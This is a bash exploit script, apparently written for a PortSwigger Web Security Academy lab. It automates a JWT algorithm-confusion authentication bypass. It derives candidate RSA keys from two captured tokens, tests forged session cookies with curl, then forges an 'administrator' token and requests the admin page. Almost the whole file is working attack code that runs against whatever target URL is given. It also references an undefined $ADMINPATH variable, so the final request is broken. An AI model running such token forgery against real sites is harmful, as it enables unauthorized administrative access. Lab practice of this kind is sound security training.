#!/usr/bin/env bash
set -euo pipefail

TARGET="$1"      # e.g. https://LABID.web-security-academy.net
TEST_PATH="$2"   # e.g. /my-account?id=wiener
ADMIN_PATH="$3"  # e.g. /admin
TOKEN1="$4"
TOKEN2="$5"

FORGERY="/c/Users/malik/jwt_tool/rsa_sign2n/standalone/jwt_forgery.py"
FORGE="/c/Users/malik/GitHub/Scripts-tools/JWT/JWT authentication bypass via algorithm confusion with no exposed key/forge_token.py"

# auto-extract kid + iss from token1's header/payload
read -r KID ISS < <(python3 -c "
import base64, json, sys
t = '$TOKEN1'
h, p, _ = t.split('.')
pad = lambda s: s + '=' * (-len(s) % 4)
hdr = json.loads(base64.urlsafe_b64decode(pad(h)))
pl = json.loads(base64.urlsafe_b64decode(pad(p)))
print(hdr['kid'], pl['iss'])
")

cd "$(dirname "$FORGERY")"
OUT=$(python3 "$FORGERY" "$TOKEN1" "$TOKEN2")
echo "$OUT"

mapfile -t PEMS < <(echo "$OUT" | grep -oP "(?<=Written to )\S+\.pem")
mapfile -t JWTS < <(echo "$OUT" | grep -oP "(?<=Tampered JWT: b')[^']+")

for i in "${!PEMS[@]}"; do
  PEM="${PEMS[$i]}"
  JWT="${JWTS[$i]}"
  STATUS=$(curl -sk -o /dev/null -w "%{http_code}" -b "session=$JWT" "$TARGET$TEST_PATH")
  echo "Testing $PEM -> HTTP $STATUS"
    if [ "$STATUS" == "200" ]; then
    echo ">>> MATCH: $PEM"
    ADMIN_TOKEN=$(python3 "$FORGE" "$PEM" --kid "$KID" --iss "$ISS" --sub administrator)
    echo -e "\n\033[1;32m==================== ADMIN TOKEN ====================\033[0m"
    echo -e "\033[1;33m$ADMIN_TOKEN\033[0m"
    echo -e "\033[1;32m======================================================\033[0m\n"
    ADMIN_STATUS=$(curl -sk -o admin_response.html -w "%{http_code}" -b "session=$ADMIN_TOKEN" "$TARGET$ADMINPATH")
    echo -e "\033[1;32m/admin response status: $ADMIN_STATUS\033[0m (full body saved to admin_response.html, not dumped here)"
    exit 0
  fi
done
echo "No candidate matched — check your tokens/kid."